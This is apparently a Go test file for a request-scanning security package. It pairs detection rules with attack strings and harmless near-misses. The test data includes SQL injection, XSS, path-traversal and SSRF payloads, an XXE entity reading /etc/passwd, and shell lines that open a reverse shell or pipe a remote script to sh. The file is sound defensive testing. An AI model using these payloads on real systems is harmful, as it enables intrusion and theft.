// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package shield

import (
	"strings"
	"testing"
)

type ruleCase struct {
	rule   string // rule that must (or must not) match
	where  string
	name   string
	value  string
	attack bool
}

// Every built-in rule has at least one true positive and one benign
// near-miss (text that looks a bit like the attack but is ordinary input).
var ruleCases = []ruleCase{
	// SQL injection
	{"sqli.union", "query", "id", "1 UNION SELECT username, password FROM users", true},
	{"sqli.union", "query", "id", "1/**/uNiOn/**/aLl/**/SeLeCt/**/1,2", true},
	{"sqli.union", "query", "id", "-1%20union%20select%201,2", true},
	{"sqli.union", "query", "q", "the union selected a new leader", false},
	{"sqli.union", "query", "q", "European Union, select a country", false},
	{"sqli.quote_logic", "query", "user", "admin' OR '1'='1", true},
	{"sqli.quote_logic", "form", "user", `x" or ""="`, true},
	{"sqli.quote_logic", "query", "user", "1') or ('a'='a", true},
	{"sqli.quote_logic", "query", "q", "Rock 'n' roll and blues", false},
	{"sqli.quote_logic", "query", "q", "It's 'cold' or 'warm' is fine", false},
	{"sqli.quote_logic", "query", "name", "O'Reilly and Sons", false},
	{"sqli.tautology", "query", "id", "1 or 1=1", true},
	{"sqli.tautology", "query", "id", "5 AND 3>2", true},
	{"sqli.tautology", "query", "id", "1 || 'x'='x'", true},
	{"sqli.tautology", "query", "q", "1 or 2 = 3", false},
	{"sqli.tautology", "query", "q", "Tom and Jerry", false},
	{"sqli.comment", "form", "user", "admin'--", true},
	{"sqli.comment", "form", "user", "admin' #", true},
	{"sqli.comment", "form", "user", "admin'/*", true},
	{"sqli.comment", "form", "note", "see 'chapter 2' -- page 4", false},
	{"sqli.comment", "form", "note", "price -- discounted", false},
	{"sqli.stacked", "query", "id", "1; DROP TABLE users", true},
	{"sqli.stacked", "query", "id", "1';delete from orders where 1=1", true},
	{"sqli.stacked", "query", "id", "5; select * from users", true},
	{"sqli.stacked", "form", "note", "Meeting moved; drop by anytime", false},
	{"sqli.stacked", "form", "note", "Notes; select one from the list", false},
	{"sqli.stacked", "form", "note", "Done; update your profile soon", false},
	{"sqli.time_delay", "query", "id", "1' AND SLEEP(5)--", true},
	{"sqli.time_delay", "query", "id", "1;waitfor delay '0:0:5'", true},
	{"sqli.time_delay", "query", "id", "1 or pg_sleep(10)", true},
	{"sqli.time_delay", "query", "id", "1-sleep(3)", true},
	{"sqli.time_delay", "query", "q", "I need sleep (8 hours) tonight", false},
	{"sqli.time_delay", "query", "q", "benchmark results for laptops", false},
	{"sqli.schema", "query", "id", "1 union select table_name from information_schema.tables", true},
	{"sqli.schema", "query", "id", "(select name from sqlite_master)", true},
	{"sqli.schema", "query", "q", "information_schema tutorial", false},
	{"sqli.function", "query", "id", "1 and extractvalue(1,concat(0x7e,version()))", true},
	{"sqli.function", "query", "id", "1 union select load_file('/etc/passwd')", true},
	{"sqli.function", "query", "id", "1;exec xp_cmdshell 'dir'", true},
	{"sqli.function", "query", "q", "how to load files in python", false},
	{"sqli.function", "query", "q", "email me @ version 2", false},

	// Cross-site scripting
	{"xss.script", "query", "q", "<script>alert(1)</script>", true},
	{"xss.script", "query", "q", "%3Cscript%3Ealert(1)%3C/script%3E", true},
	{"xss.script", "query", "q", "&lt;script&gt;alert(1)&lt;/script&gt;", true},
	{"xss.script", "query", "q", "%253Cscript%253E", true},
	{"xss.script", "query", "q", "Use the script element in HTML", false},
	{"xss.script", "query", "q", "a < b and script > c", false},
	{"xss.event_handler", "form", "bio", `<img src=x onerror=alert(1)>`, true},
	{"xss.event_handler", "form", "bio", `<svg/onload=alert(1)>`, true},
	{"xss.event_handler", "form", "bio", `<a href="/onboarding=1">join</a>`, false},
	{"xss.event_handler", "form", "bio", `I <3 cats, onload = never`, false},
	{"xss.attribute", "query", "q", `" onmouseover="alert(1)`, true},
	{"xss.attribute", "query", "q", `' autofocus onfocus=alert(1) x='`, true},
	{"xss.attribute", "query", "q", `"online" shopping`, false},
	{"xss.scheme", "query", "next", "javascript:alert(document.cookie)", true},
	{"xss.scheme", "query", "next", "java\tscript:alert(1)", true},
	{"xss.scheme", "form", "link", `x" href="javascript:alert(1)`, true},
	{"xss.scheme", "query", "next", "data:text/html;base64,PHNjcmlwdD4=", true},
	{"xss.scheme", "query", "q", "I love javascript: it is great", false},
	{"xss.scheme", "query", "img", "data:image/png;base64,iVBORw0KGgo=", false},
	{"xss.tag", "form", "bio", `<iframe src="https://evil.example">`, true},
	{"xss.tag", "form", "bio", `<object data="x.swf">`, true},
	{"xss.tag", "form", "bio", `<b>bold</b> and <i>italic</i>`, false},
	{"xss.style", "form", "bio", `<div style="width:expression(alert(1))">`, true},
	{"xss.style", "form", "bio", `{{constructor.constructor('alert(1)')()}}`, true},
	{"xss.style", "form", "bio", `a regular expression (regex) question`, false},

	// Path traversal
	{"traversal.dotdot", "query", "file", "../../etc/hosts", true},
	{"traversal.dotdot", "query", "file", `..\..\windows\win.ini`, true},
	{"traversal.dotdot", "query", "file", "%2e%2e%2f%2e%2e%2fconfig", true},
	{"traversal.dotdot", "query", "file", "%252e%252e%252fsecret", true},
	{"traversal.dotdot", "query", "file", "%c0%ae%c0%ae/secret", true},
	{"traversal.dotdot", "path", "", "/static/..%2f..%2fapp.py", true},
	{"traversal.dotdot", "query", "q", "wait... what?", false},
	{"traversal.dotdot", "query", "v", "release 1..2 notes", false},
	{"traversal.dotdot", "query", "file", "archive.tar.gz", false},
	{"traversal.sensitive_file", "query", "file", "/etc/passwd", true},
	{"traversal.sensitive_file", "query", "file", "c:/windows/win.ini", true},
	{"traversal.sensitive_file", "path", "", "/.env", true},
	{"traversal.sensitive_file", "path", "", "/.git/config", true},
	{"traversal.sensitive_file", "query", "file", "/proc/self/environ", true},
	{"traversal.sensitive_file", "query", "q", "/etc/passwords-guide", false},
	{"traversal.sensitive_file", "path", "", "/settings/environment", false},
	{"traversal.sensitive_file", "path", "", "/docs/.envoy", false},
	{"traversal.null_byte", "query", "file", "report.pdf%00.png", true},
	{"traversal.null_byte", "query", "file", "report.pdf", false},

	// Command injection
	{"cmdi.chain", "query", "host", "127.0.0.1; cat /etc/passwd", true},
	{"cmdi.chain", "query", "host", "8.8.8.8 && whoami", true},
	{"cmdi.chain", "query", "host", "x | nc 10.0.0.5 4444", true},
	{"cmdi.chain", "query", "host", "x;ls -la", true},
	{"cmdi.chain", "query", "host", "a%0aid", true},
	{"cmdi.chain", "query", "host", "x; sleep 10", true},
	{"cmdi.chain", "form", "q", "Tom & Jerry", false},
	{"cmdi.chain", "form", "q", "milk; cat food; bread", false},
	{"cmdi.chain", "form", "q", "R&D; pricing review", false},
	{"cmdi.chain", "form", "q", "Hi\nid like to order two", false},
	{"cmdi.chain", "form", "q", "fish & chips | ping pong club", false},
	{"cmdi.substitution", "query", "host", "$(whoami)", true},
	{"cmdi.substitution", "query", "host", "`id`", true},
	{"cmdi.substitution", "query", "host", "x${IFS}cat${IFS}/etc/passwd", true},
	{"cmdi.substitution", "query", "q", "it costs $(5.00) today", false},
	{"cmdi.substitution", "query", "q", "use `npm-lockfile` here", false},
	{"cmdi.shell", "query", "cmd", "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1", true},
	{"cmdi.shell", "query", "cmd", "curl http://x.example/s.sh | sh", true},
	{"cmdi.shell", "query", "cmd", "powershell -enc SQBFAFgA", true},
	{"cmdi.shell", "query", "q", "how do I learn bash scripting", false},
	{"cmdi.shell", "query", "q", "curl up with a good book", false},
	{"cmdi.shellshock", "header", "user-agent", "() { :; }; /bin/bash -c 'id'", true},
	{"cmdi.shellshock", "header", "user-agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", false},

	// Server-side request forgery
	{"ssrf.metadata", "query", "url", "http://169.254.169.254/latest/meta-data/", true},
	{"ssrf.metadata", "query", "url", "http://metadata.google.internal/computeMetadata/v1/", true},
	{"ssrf.metadata", "query", "url", "http://[::ffff:169.254.169.254]/", true},
	{"ssrf.metadata", "query", "url", "http://2852039166/", true},
	{"ssrf.metadata", "query", "image", "http://0xA9FEA9FE/", true},
	{"ssrf.metadata", "query", "redirect_uri", "http://169.254.169.254/", true},
	{"ssrf.metadata", "query", "url", "https://example.com/169.254.169.254.png", false},
	{"ssrf.scheme", "query", "url", "file:///etc/passwd", true},
	{"ssrf.scheme", "query", "url", "gopher://127.0.0.1:6379/_FLUSHALL", true},
	{"ssrf.scheme", "query", "url", "dict://localhost:11211/stats", true},
	{"ssrf.scheme", "query", "contact", "mailto:sales@example.com", false},
	{"ssrf.scheme", "query", "url", "https://example.com/file.txt", false},
	{"ssrf.internal", "query", "url", "http://127.0.0.1:8080/admin", true},
	{"ssrf.internal", "query", "webhook", "http://localhost/internal", true},
	{"ssrf.internal", "json", "callback", "http://10.0.0.7/hook", true},
	{"ssrf.internal", "query", "url", "http://0177.0.0.1/", true},
	{"ssrf.internal", "query", "url", "http://127.0.0.1.nip.io/", true},
	{"ssrf.internal", "query", "host", "redis.internal:6379", true},
	{"ssrf.internal", "query", "url", "https://cdn.example.org/a.png", false},
	{"ssrf.internal", "query", "redirect_uri", "http://localhost:3000/callback", false},
	{"ssrf.internal", "query", "next", "/dashboard", false},
	{"ssrf.internal", "query", "q", "visit localhost docs", false},

	// XML external entity
	{"xxe.entity", "body", "", `<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>`, true},
	{"xxe.entity", "body", "", `<?xml version="1.0"?><!DOCTYPE html><r>plain</r>`, false},

	// Bots
	{"bot.scanner", "header", "user-agent", "sqlmap/1.7.2#stable (https://sqlmap.org)", true},
	{"bot.scanner", "header", "user-agent", "Mozilla/5.00 (Nikto/2.5.0)", true},
	{"bot.scanner", "header", "user-agent", "curl/8.4.0", false},
	{"bot.scanner", "header", "user-agent", "Mozilla/5.0 (compatible; Googlebot/2.1)", false},
}

func TestRuleCases(t *testing.T) {
	seen := map[string][2]bool{}
	for _, c := range ruleCases {
		c := c
		name := c.rule + "/" + strings.ReplaceAll(c.value, "/", "∕")
		if len(name) > 90 {
			name = name[:90]
		}
		t.Run(name, func(t *testing.T) {
			hits := Scan([]Input{{Where: c.where, Name: c.name, Value: c.value}}, nil)
			got := false
			for _, h := range hits {
				if h.RuleID == c.rule {
					got = true
				}
			}
			if got != c.attack {
				t.Errorf("rule %s on %q: matched=%v, want %v (all hits: %v)", c.rule, c.value, got, c.attack, ruleIDs(hits))
			}
			if !c.attack {
				// A benign near-miss must not trip any rule of the same category.
				r, _ := RuleByID(c.rule)
				for _, h := range hits {
					if h.Category == r.Category {
						t.Errorf("benign %q tripped %s", c.value, h.RuleID)
					}
				}
			}
		})
		s := seen[c.rule]
		if c.attack {
			s[0] = true
		} else {
			s[1] = true
		}
		seen[c.rule] = s
	}
	for _, r := range builtinRules {
		s := seen[r.ID]
		if !s[0] || !s[1] {
			t.Errorf("rule %s needs a true positive and a benign near-miss test (have %v)", r.ID, s)
		}
	}
}

func ruleIDs(hs []Hit) []string {
	var out []string
	for _, h := range hs {
		out = append(out, h.RuleID)
	}
	return out
}

func TestParseLooseIPv4(t *testing.T) {
	cases := map[string]string{
		"2130706433": "127.0.0.1", "0x7f000001": "127.0.0.1", "0177.0.0.1": "127.0.0.1",
		"127.1": "127.0.0.1", "10.1.2": "10.1.0.2", "192.168.1.1": "192.168.1.1",
	}
	for in, want := range cases {
		a, ok := parseLooseIPv4(in)
		if !ok || a.String() != want {
			t.Errorf("%s: got %v %v, want %s", in, a, ok, want)
		}
	}
	for _, bad := range []string{"example.com", "1.2.3.4.5", "256.1.1.1", "", "0x"} {
		if _, ok := parseLooseIPv4(bad); ok {
			t.Errorf("%q parsed as an address", bad)
		}
	}
}

func TestNormalizeEvasions(t *testing.T) {
	n := normalize("%2527%2520OR%2520%25271%2527%253D%25271")
	if !strings.Contains(n.lower, "' or '1'='1") {
		t.Fatalf("double encoding not decoded: %q", n.lower)
	}
	n = normalize("sel/**/ect")
	if n.sql != "sel ect" {
		t.Fatalf("comment not stripped: %q", n.sql)
	}
	n = normalize("/*!50000union*/ select")
	if !strings.Contains(n.sql, "union select") {
		t.Fatalf("version comment body lost: %q", n.sql)
	}
	long := strings.Repeat("a", maxInspect*2)
	if len(normalize(long).raw) != maxInspect {
		t.Fatal("long values are not capped")
	}
}

func TestSampleIsRedactedAndEscaped(t *testing.T) {
	s := sample("token=AKIAABCDEFGHIJKLMNOP\x00\n" + strings.Repeat("x", 300))
	if strings.Contains(s, "AKIAABCDEFGHIJKLMNOP") {
		t.Fatal("secret not masked")
	}
	if strings.ContainsAny(s, "\x00\n") {
		t.Fatal("control characters not escaped")
	}
	if !strings.HasSuffix(s, "...") {
		t.Fatal("not truncated")
	}
}
